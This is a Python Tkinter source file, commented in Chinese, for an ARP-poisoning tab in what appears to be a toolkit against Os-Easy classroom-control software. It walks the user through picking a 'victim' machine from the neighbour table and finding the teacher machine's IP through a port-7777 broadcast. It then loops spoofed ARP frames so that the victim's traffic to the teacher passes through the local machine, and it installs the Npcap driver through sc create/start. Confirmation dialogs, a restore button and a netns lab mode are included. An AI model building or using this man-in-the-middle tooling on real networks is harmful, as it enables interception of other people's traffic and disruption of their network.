# -*- coding: utf-8 -*-
"""ARP 二层页：把本机放到教师 IP 上（投毒 / 恢复）与 netns 实验入口。

改造要点（2026-11-28）：原来是一张要用户自己填 7 个参数的裸表单 —— 接口名、受害机
MAC、教师机 MAC 全要手抄，默认值还是演示数据，点下去只会报错。现在按「谁、在哪、
怎么做」三段组织，能自动取的都自动取：

  ① 环境检查 —— AF_PACKET 与 root 是否具备（不具备就把按钮全灰，并说清原因）
  ② 选目标   —— 网卡下拉（MAC 自动显示）、受害机从邻居表里选（IP+MAC 一起带）、
                教师机 IP 可从 7777 广播里发现
  ③ 执行     —— 试运行 / 开始投毒 / 停止 / 恢复；投毒是循环，所以必须有「停止」

危险动作仍然要二次确认；高级参数（手工 MAC、间隔、次数）折叠起来，默认不干扰。
"""
from __future__ import annotations

import threading
import tkinter as tk
from tkinter import ttk

from oseasy_toolkit.app.gui.common.interval import fmt_interval
from oseasy_toolkit.app.gui.common.widgets import LogPanel
from oseasy_toolkit.features.discovery import arp as ARP
from oseasy_toolkit.features.discovery import teacher_finder as TF
from oseasy_toolkit.features.preferences import timing


class ArpTab(ttk.Frame):
    """ARP 页：环境检查 → 选目标 → 执行。"""

    def __init__(self, parent, app):
        ttk.Frame.__init__(self, parent, padding=6)
        self.app = app
        self._stop = threading.Event()      # 投毒循环的停止标志
        self._poisoning = False
        self._ok = False
        self._ifaces = []
        self._neigh = []
        self.v_iface = tk.StringVar()
        self.v_victim = tk.StringVar()
        self.v_tip = tk.StringVar()
        self.v_tmac = tk.StringVar()
        self.v_vmac = tk.StringVar()
        self.v_int = tk.StringVar(value=fmt_interval(timing.get("arp.send_s")))
        self.v_count = tk.StringVar(value="10")
        self.v_adv = tk.BooleanVar(value=False)
        self.v_lab = tk.BooleanVar(value=False)
        self.v_out = tk.StringVar(value="/tmp/arp_lab.json")
        self.v_keep = tk.BooleanVar(value=False)
        self._build()
        self._refresh_env()
        self.log.log("用法：① 看环境 → ② 选网卡与受害机（下拉来自邻居表，可先点「刷新邻居表」）"
                     " → ③ 先「试运行」看帧，确认后再「开始投毒」，做完点「恢复」。", "info")

    # ---- 装配 ----------------------------------------------------------
    def _build(self):
        self.columnconfigure(0, weight=1)
        self._build_env()
        self._build_target()
        self._build_run()
        self._build_advanced()
        self._build_lab()
        self._build_log()
        self.rowconfigure(7, weight=1)

    def _build_env(self):
        box = ttk.LabelFrame(self, text="① 环境检查", padding=6)
        box.grid(row=0, column=0, sticky="we")
        box.columnconfigure(1, weight=1)
        self.lbl_env = ttk.Label(box, text="检查中…")
        self.lbl_env.grid(row=0, column=0, sticky="w")
        ttk.Button(box, text="重新检查", command=self._refresh_env).grid(
            row=0, column=2, sticky="e")
        # 修复入口**常驻**：靠"先失败"才能发现的入口等于没有入口，而且截图/文档里也看不到。
        # 后端已就绪时只置灰并说明原因（不用隐藏）。
        self.repair_bar = ttk.Frame(box)
        self.repair_bar.grid(row=2, column=0, columnspan=3, sticky="w", pady=(6, 0))
        ttk.Label(self.repair_bar, text="Windows 缺后端时：",
                  foreground="#666666").pack(side="left", padx=(0, 6))
        self.btn_portable = ttk.Button(
            self.repair_bar, text="解包并使用（不装安装器 / 不重启）",
            command=self._portable_install)
        self.btn_portable.pack(side="left")
        self.btn_npcap = ttk.Button(self.repair_bar, text="跑官方安装器（/S 静默）",
                                    command=self._install_npcap)
        self.btn_npcap.pack(side="left", padx=(8, 0))
        self.btn_undo = ttk.Button(self.repair_bar, text="撤销（删驱动服务）",
                                   command=self._portable_remove)
        self.btn_undo.pack(side="left", padx=(8, 0))
        # 动态说明：后端已就绪时解释"为什么这三项是灰的"，省得用户以为坏了
        self.lbl_repair = ttk.Label(self.repair_bar, text="", foreground="#888888")
        self.lbl_repair.pack(side="left", padx=(10, 0))
        ttk.Label(box, justify="left", wraplength=1150, foreground="#666666", text=(
            "这个页签发的是二层原始帧：Linux 用 AF_PACKET（需 root）；"
            "Windows 没有 AF_PACKET，只能借系统里已装的 Npcap 驱动（wpcap.dll，需管理员）。"
            "两者都不需要装任何 Python 第三方包。\n"
            "Windows 缺少后端时有两个办法：「解包并使用」直接从 x64\\npcapSetup.exe 里解出 "
            "wpcap.dll / Packet.dll / NPCAP.sys 三个文件，复制驱动并 sc create+start（当场生效、" 
            "不需重启、可「撤销」）；或者「跑官方安装器」静默 /S 安装。两者都要管理员。\n"
            "投毒会让受害机把「教师机 IP」解析到本机 MAC，它到教师机的流量就会经过本机；"
            "做完务必点「恢复」，否则受害机要等 ARP 缓存过期才恢复联网。"
        )).grid(row=1, column=0, columnspan=3, sticky="w", pady=(6, 0))

    def _build_target(self):
        box = ttk.LabelFrame(self, text="② 选目标", padding=6)
        box.grid(row=1, column=0, sticky="we", pady=(6, 0))
        box.columnconfigure(1, weight=1)

        ttk.Label(box, text="网卡").grid(row=0, column=0, sticky="e", padx=(0, 6))
        self.cb_iface = ttk.Combobox(box, textvariable=self.v_iface,
                                     state="readonly", width=18)
        self.cb_iface.grid(row=0, column=1, sticky="w")
        self.cb_iface.bind("<<ComboboxSelected>>", lambda _e: self._on_iface())
        self.lbl_iface = ttk.Label(box, text="", foreground="#666666")
        self.lbl_iface.grid(row=0, column=2, columnspan=2, sticky="w", padx=(8, 0))

        ttk.Label(box, text="受害机").grid(row=1, column=0, sticky="e",
                                        padx=(0, 6), pady=(4, 0))
        self.cb_victim = ttk.Combobox(box, textvariable=self.v_victim, width=30)
        self.cb_victim.grid(row=1, column=1, sticky="w", pady=(4, 0))
        ttk.Button(box, text="刷新邻居表", command=self._refresh_neighbors).grid(
            row=1, column=2, sticky="w", padx=(8, 0), pady=(4, 0))
        # 动态提示：下拉框本身是空白的（未选中），不写清"有几条可选"用户会以为没数据
        self.lbl_neigh = ttk.Label(box, text="", foreground="#888888")
        self.lbl_neigh.grid(row=1, column=3, sticky="w", padx=(8, 0), pady=(4, 0))

        ttk.Label(box, text="教师机 IP").grid(row=2, column=0, sticky="e",
                                          padx=(0, 6), pady=(4, 0))
        ttk.Entry(box, textvariable=self.v_tip, width=22).grid(
            row=2, column=1, sticky="w", pady=(4, 0))
        ttk.Button(box, text="从 7777 发现", command=self._find_teacher).grid(
            row=2, column=2, sticky="w", padx=(8, 0), pady=(4, 0))
        ttk.Label(box, text="教师机正在广播时能自动填上；也可以手输",
                  foreground="#888888").grid(row=2, column=3, sticky="w", padx=(8, 0),
                                             pady=(4, 0))

    def _build_run(self):
        run = ttk.LabelFrame(self, text="③ 执行", padding=6)
        run.grid(row=2, column=0, sticky="we", pady=(6, 0))
        self.btn_dry = ttk.Button(run, text="试运行（只构造帧）", command=self.dry)
        self.btn_poison = ttk.Button(run, text="开始投毒", command=self.poison)
        self.btn_stop = ttk.Button(run, text="停止", command=self.stop, state="disabled")
        self.btn_restore = ttk.Button(run, text="恢复", command=self.restore)
        for i, btn in enumerate((self.btn_dry, self.btn_poison,
                                 self.btn_stop, self.btn_restore)):
            btn.grid(row=0, column=i, sticky="w", padx=(0 if i == 0 else 8, 0))
        self.lbl_progress = ttk.Label(run, text="未开始", foreground="#666666")
        self.lbl_progress.grid(row=1, column=0, columnspan=4, sticky="w", pady=(6, 0))
        self._action_btns = [self.btn_dry, self.btn_poison, self.btn_restore]

    def _build_advanced(self):
        ttk.Checkbutton(self, text="高级参数（手工 MAC / 间隔 / 次数）",
                        variable=self.v_adv, command=self._toggle_adv).grid(
            row=3, column=0, sticky="w", pady=(8, 0))
        self.adv = ttk.LabelFrame(self, text="高级参数", padding=6)
        self.adv.grid(row=4, column=0, sticky="we")
        self.adv.columnconfigure(1, weight=1)
        rows = [("受害机 MAC", self.v_vmac, "留空 = 从邻居表查；查不到就手填"),
                ("教师机真实 MAC", self.v_tmac, "恢复时要用；留空 = 从邻居表查"),
                ("间隔秒", self.v_int, "每帧之间的等待"),
                ("次数", self.v_count, "0 = 一直发到点「停止」（需要停止按钮，见上）")]
        for i, (label, var, note) in enumerate(rows):
            ttk.Label(self.adv, text=label).grid(row=i, column=0, sticky="e",
                                                 padx=(0, 6), pady=3)
            ttk.Entry(self.adv, textvariable=var, width=22).grid(
                row=i, column=1, sticky="w", pady=3)
            ttk.Label(self.adv, text=note, foreground="#888888").grid(
                row=i, column=2, sticky="w", padx=(8, 0), pady=3)
        self.adv.grid_remove()

    def _build_lab(self):
        ttk.Checkbutton(self, text="实验：netns 链路复现（可选，Linux root）",
                        variable=self.v_lab, command=self._toggle_lab).grid(
            row=5, column=0, sticky="w", pady=(6, 0))
        lab = ttk.LabelFrame(self, text="netns 实验", padding=6)
        lab.grid(row=6, column=0, sticky="we")
        lab.columnconfigure(1, weight=1)
        ttk.Label(lab, text="结果 JSON").grid(row=0, column=0, sticky="e", padx=(0, 6))
        ttk.Entry(lab, textvariable=self.v_out, width=26).grid(row=0, column=1, sticky="w")
        ttk.Checkbutton(lab, text="保留 netns（调试用）", variable=self.v_keep).grid(
            row=1, column=1, sticky="w", pady=(4, 0))
        ttk.Button(lab, text="运行实验", command=self.lab).grid(
            row=2, column=1, sticky="w", pady=(6, 0))
        ttk.Label(lab, justify="left", wraplength=1000, foreground="#888888", text=(
            "它会在独立的网络命名空间里搭一套「教师 + 学生」链路，跑 baseline → poison → restore "
            "三段并判定 PASS/FAIL，用来验证投毒逻辑本身正确。不影响本机真实网卡，"
            "也不需要先填上面的目标。"
        )).grid(row=3, column=0, columnspan=2, sticky="w", pady=(6, 0))
        self.lab_frame = lab
        self.lab_frame.grid_remove()

    def _build_log(self):
        right = ttk.LabelFrame(self, text="日志", padding=4)
        right.grid(row=7, column=0, sticky="nsew", pady=(6, 0))
        self.log = LogPanel(right, height=14)
        self.log.pack(fill="both", expand=True)
        ttk.Button(right, text="清空", command=self.log.clear).pack(anchor="e")

    # ---- 折叠 ----------------------------------------------------------
    def _toggle_adv(self):
        if self.v_adv.get():
            self.adv.grid()
        else:
            self.adv.grid_remove()

    def _toggle_lab(self):
        if self.v_lab.get():
            self.lab_frame.grid()
        else:
            self.lab_frame.grid_remove()

    # ---- 环境 / 邻居 --------------------------------------------------
    def _log_async(self, text, tag="info"):
        """把日志切回主线程：工作线程里直接碰 Tk 会造成偶发假死。"""
        self.app.bg.post(lambda: self.log.log(text, tag))

    def _refresh_env(self):
        kind, why = ARP.backend()
        ok = kind != "none"
        self._ok = ok
        self.lbl_env.config(text=("✔ " if ok else "✘ ") + why,
                            foreground="#1e7b34" if ok else "#b00020")
        cur = self.v_iface.get()
        self._ifaces = ARP.list_ifaces()
        names = [n for n, _mac in self._ifaces]
        self.cb_iface.config(values=names,
                             state="readonly" if names else "disabled")
        if cur in names:
            self.v_iface.set(cur)
        elif names:
            self.v_iface.set(ARP.default_iface() or names[0])
        self._on_iface()
        for btn in self._action_btns:
            btn.config(state="normal" if ok else "disabled")
        # 修复入口常驻；后端已就绪时置灰（SC/Npcap 只对 Windows 有意义，且不该让人白点）
        path, _note = ARP.installer()
        can_install = bool(path)
        eligible, _why = ARP.portable_available()
        # "可用"的判据：Windows + 找得到安装器。Linux 上后端本来就通，这两个按钮没有意义
        can_fix = (not ok) and eligible and can_install
        self.btn_portable.config(state="normal" if can_fix else "disabled")
        self.btn_npcap.config(state="normal" if ((not ok) and can_install) else "disabled")
        self.btn_undo.config(state="normal" if ((not ok) and eligible) else "disabled")
        if ok:
            self.lbl_repair.config(text="（当前后端已就绪，这三项只在 Windows 缺 Npcap 时用）")
        elif not can_install:
            self.lbl_repair.config(text="（安装目录里没有 npcapSetup.exe，无法自动修复）")
        else:
            self.lbl_repair.config(text="（点「解包并使用」即可，不需重启）")
        if not ok:
            self.lbl_progress.config(text="当前环境无法执行，见上方说明")
        elif not names:
            self.lbl_progress.config(text="没找到网卡（/sys/class/net 为空？）")

    def _install_npcap(self):
        """装 Npcap（提权 + /S 静默），装完自动复检。"""
        path, note = ARP.installer()
        if not path:
            self.log.log(note, "err")
            return
        if not self.app.confirm(
                "将运行：\n%s\n\n静默参数 /S，会弹 UAC 请求管理员权限。\n"
                "Npcap 是抓包驱动（Os-Easy 自带的 %s 也在用它），"
                "本工具不用任何 Python 第三方包。\n\n继续？" % (path, "LISSNetInfoSniffer")):
            return
        self.log.log("正在安装 Npcap：%s" % note, "info")
        self.lbl_progress.config(text="正在安装 Npcap…", foreground="#1f4e79")

        def work():
            return ARP.install(timeout=300)

        self.app.bg.submit(work, on_done=self._npcap_done,
                           on_error=lambda e: self.log.log("安装失败: %s" % e, "err"))

    def _portable_install(self):
        """解包 + 装驱动（sc create/start）+ 指向解包目录。不跑安装器、不重启。"""
        if not self.app.confirm(
                "将从 x64\\npcapSetup.exe 里解出三个文件到临时目录：\n"
                "  wpcap.dll（用户态 pcap API）\n"
                "  Packet.dll（它的下层）\n"
                "  NPCAP.sys（内核驱动，已签名）\n\n"
                "然后把 NPCAP.sys 复制到 System32\\drivers 并 sc create + sc start。\n"
                "start=demand 的驱动 sc start 即生效，**不需要重启**；随时可用「撤销」删掉。\n"
                "需要管理员权限。继续？"):
            return
        self.log.log("正在解包并安装驱动…", "info")
        self.lbl_progress.config(text="正在解包 / 装驱动…", foreground="#1f4e79")
        self.app.bg.submit(lambda: ARP.portable_install(),
                           on_done=self._portable_done,
                           on_error=lambda e: self.log.log("解包安装失败: %s" % e, "err"))

    def _portable_done(self, res):
        ok, msg, results = res
        for desc, okc, out in results:
            self.log.log("%s：%s" % (desc, "成功" if okc else "失败"),
                         "done" if okc else "err")
            if not okc and out:
                self.log.log("    %s" % out.splitlines()[-1][:160], "warn")
        self.log.log(msg, "done" if ok else "err")
        self._refresh_env()

    def _portable_remove(self):
        """撤销：sc stop + sc delete，并解除解包目录绑定。"""
        if not self.app.confirm("将执行 sc stop NPCAP → sc delete NPCAP，并解除解包目录。\n"
                                "（解出来的临时文件不会自动删除，重启后系统也可能已清空。）\n\n继续？"):
            return
        self.app.bg.submit(lambda: ARP.portable_remove(),
                           on_done=lambda res: (
                               self.log.log(res[1], "done" if res[0] else "err"),
                               self._refresh_env()),
                           on_error=lambda e: self.log.log("撤销失败: %s" % e, "err"))

    def _npcap_done(self, res):
        ok, note = res
        self.log.log(note, "done" if ok else "err")
        self._refresh_env()
        kind, why = ARP.backend()
        if kind != "none":
            self.log.log("后端已可用：%s" % why, "done")
        else:
            self.log.log("仍未就绪：%s（可能要先重启系统）" % why, "warn")

    def _on_iface(self):
        mac = dict(self._ifaces).get(self.v_iface.get(), "")
        self.lbl_iface.config(text=("MAC " + mac) if mac else "")
        self._refresh_neighbors(announce=False)

    def _refresh_neighbors(self, announce=True):
        iface = self.v_iface.get()
        # 不过滤网卡：跨网卡的目标也要能在这里选中（选错了在 poison() 里有提示）
        self._neigh = ARP.neighbors()
        labels = ["%s (%s) · %s" % (row["ip"], row["mac"], row["iface"])
                  for row in self._neigh]
        self.cb_victim.config(values=labels)
        self.lbl_neigh.config(
            text=("邻居表 %d 条，点下拉选择" % len(labels)) if labels
            else "邻居表为空：先 ping 目标，或展开「高级参数」手填 MAC")
        if announce:
            if labels:
                self.log.log("邻居表：%d 条（当前网卡 %s）" % (len(labels), iface or "-"), "info")
            else:
                self.log.log("邻居表是空的：先 ping 一下目标，或展开「高级参数」手填 MAC", "warn")
        # 教师机 MAC 同网段时顺手补上（用户还要点「恢复」，那里必须用到）
        tip = self.v_tip.get().strip()
        if tip and not self.v_tmac.get().strip():
            mac = ARP.mac_of(tip, iface)
            if mac:
                self.v_tmac.set(mac)

    # ---- 取值 ----------------------------------------------------------
    def _victim_ip(self):
        return self.v_victim.get().split("(")[0].strip()

    def _victim_mac(self):
        """「IP (MAC)」里带 MAC 就用它；纯 IP 时查邻居表；再退到高级里手填的值。"""
        raw = self.v_victim.get().strip()
        if "(" in raw and ")" in raw:
            mac = raw[raw.index("(") + 1:raw.rindex(")")].strip()
            if mac:
                return mac
        if self.v_vmac.get().strip():
            return self.v_vmac.get().strip()
        return ARP.mac_of(self._victim_ip(), self.v_iface.get())

    def _teacher_mac(self):
        return self.v_tmac.get().strip() or ARP.mac_of(self.v_tip.get().strip(),
                                                      self.v_iface.get())

    # ---- 动作 ----------------------------------------------------------
    def dry(self):
        ip, mac = self._victim_ip(), self._victim_mac()
        if not ip:
            self.log.log("先选一台受害机（或手输 IP）", "warn")
            return
        if not mac:
            self.log.log("取不到受害机 MAC：先 ping 一下它，或展开「高级参数」手填", "warn")
            return
        if not self.v_tip.get().strip():
            self.log.log("教师机 IP 还没填", "warn")
            return
        try:
            frame = ARP.poison(self.v_iface.get(), ip, mac, self.v_tip.get().strip(),
                               attacker_mac=None, dry_run=True)
        except Exception as exc:                       # noqa: BLE001
            self.log.log("构造失败: %s" % exc, "err")
            return
        self.log.log("ARP 帧 %d B：%s" % (len(frame), frame.hex()), "info")
        self.log.log("只是构造，没发出去。确认无误再点「开始投毒」。", "dim")

    def poison(self):
        if self._poisoning:
            self.log.log("已经在投毒中，先点「停止」", "warn")
            return
        ip, mac = self._victim_ip(), self._victim_mac()
        tip = self.v_tip.get().strip()
        if not ip or not mac or not tip:
            self.log.log("受害机 IP / MAC、教师机 IP 三者都要有", "err")
            return
        if ip == tip:
            self.log.log("教师机 IP 与受害机 IP 相同，检查一下输入", "err")
            return
        iface = self.v_iface.get()
        for row in self._neigh:
            if row["ip"] == ip and iface and row["iface"] != iface:
                self.log.log("提示：%s 在网卡 %s 上，当前选的是 %s，投毒可能发不到它。"
                             % (ip, row["iface"], iface), "warn")
                break
        if not self.app.confirm(
                "要把受害机（%s）眼中的「教师机 %s」指向本机 MAC。\n\n"
                "影响：它到教师机的流量会经过本机，期间可能断网；\n"
                "结束后请务必点「恢复」，否则要等 ARP 缓存过期。\n\n"
                "仅限授权环境。继续？" % (ip, tip)):
            return
        try:
            interval = float(self.v_int.get() or 2)
        except ValueError:
            interval = 2.0
        try:
            count = int(self.v_count.get() or 0)
        except ValueError:
            count = 0
        if interval <= 0:
            interval = 2.0
        timing.set_value("arp.send_s", interval)       # 记住这次用的间隔

        self._stop.clear()
        self._poisoning = True
        self.btn_poison.config(state="disabled")
        self.btn_stop.config(state="normal")
        self.lbl_progress.config(text="开始发送…", foreground="#1f4e79")

        def work():
            sent = 0
            first = True
            while not self._stop.is_set():
                ARP.poison(iface, ip, mac, tip, interval=interval, count=1,
                           on_log=(lambda t: self._log_async(t)) if first else None)
                first = False
                sent += 1
                if sent % 5 == 0:
                    self.app.bg.post(
                        lambda n=sent: self.lbl_progress.config(
                            text="已发送 %d 帧" % n, foreground="#1f4e79"))
                if count and sent >= count:
                    break
                if self._stop.wait(interval):
                    break
            return sent

        self.app.bg.submit(work, on_done=self._poison_done,
                           on_error=self._poison_error)

    def _poison_done(self, sent):
        self._poisoning = False
        self.btn_stop.config(state="disabled")
        self.btn_poison.config(state="normal" if self._ok else "disabled")
        if self._stop.is_set():
            self.log.log("已停止，共发送 %s 帧。记得点「恢复」。" % sent, "warn")
            self.lbl_progress.config(text="已停止（共 %s 帧）" % sent, foreground="#b26a00")
        else:
            self.log.log("投毒结束，发送 %s 帧。记得点「恢复」。" % sent, "done")
            self.lbl_progress.config(text="投毒结束（%s 帧）" % sent, foreground="#1e7b34")

    def _poison_error(self, exc):
        self._poisoning = False
        self.btn_stop.config(state="disabled")
        self.btn_poison.config(state="normal" if self._ok else "disabled")
        self.log.log("投毒失败: %s" % exc, "err")
        self.lbl_progress.config(text="失败", foreground="#b00020")

    def stop(self):
        if not self._poisoning:
            return
        self._stop.set()
        self.lbl_progress.config(text="正在停止…", foreground="#b26a00")
        self.btn_stop.config(state="disabled")

    def restore(self):
        ip, mac = self._victim_ip(), self._victim_mac()
        tmac = self._teacher_mac()
        tip = self.v_tip.get().strip()
        if not ip or not mac:
            self.log.log("恢复需要受害机 IP 与 MAC（同上）", "err")
            return
        if not tmac:
            self.log.log("不知道教师机真实 MAC：先 ping 教师机刷新邻居表，"
                         "或展开「高级参数」手填", "err")
            return

        def work():
            return ARP.restore(self.v_iface.get(), ip, mac, tip, tmac,
                               on_log=lambda t: self._log_async(t))
        self.app.bg.submit(
            work,
            on_done=lambda n: self._restore_done(n),
            on_error=lambda e: self.log.log("恢复失败: %s" % e, "err"))

    def _restore_done(self, count):
        self.log.log("恢复完成（%s 帧）。受害机应重新学到正确的教师机 MAC。" % count, "done")
        self.lbl_progress.config(text="已恢复", foreground="#1e7b34")

    def _find_teacher(self):
        self.log.log("监听 7777 找教师机（最多 5 秒）…", "info")

        def work():
            return TF.find_teacher(timeout=5.0)
        self.app.bg.submit(work, on_done=self._teacher_done,
                           on_error=lambda e: self.log.log("发现失败: %s" % e, "err"))

    def _teacher_done(self, res):
        ip = getattr(res, "ip", "") or ""
        reason = getattr(res, "reason", "?")
        if not ip:
            self.log.log("没听到 teacherip（reason=%s）。教师机没在广播，或不同网段。" % reason,
                         "warn")
            return
        self.v_tip.set(ip)
        self.log.log("教师机 IP：%s" % ip, "done")
        mac = ARP.mac_of(ip, self.v_iface.get())
        if mac:
            self.v_tmac.set(mac)
            self.log.log("教师机 MAC（邻居表）：%s" % mac, "info")
        else:
            self.log.log("教师机不在本网段，恢复时要手工填它的 MAC", "warn")

    def lab(self):
        out_path = self.v_out.get().strip() or "/tmp/arp_lab.json"
        keep = bool(self.v_keep.get())

        def work():
            return ARP.run_lab(out_path=out_path, keep=keep)
        self.app.bg.submit(
            work,
            on_done=lambda rc: self.log.log("实验结束 rc=%s（结果见 %s）" % (rc, out_path),
                                            "done" if rc == 0 else "warn"),
            on_error=lambda e: self.log.log("实验失败: %s" % e, "err"))

    def shutdown(self):
        """退出钩子：通知投毒循环停下（netns 实验无停止入口，只能等它跑完）。"""
        self._stop.set()
        self._poisoning = False


__all__ = ["ArpTab"]
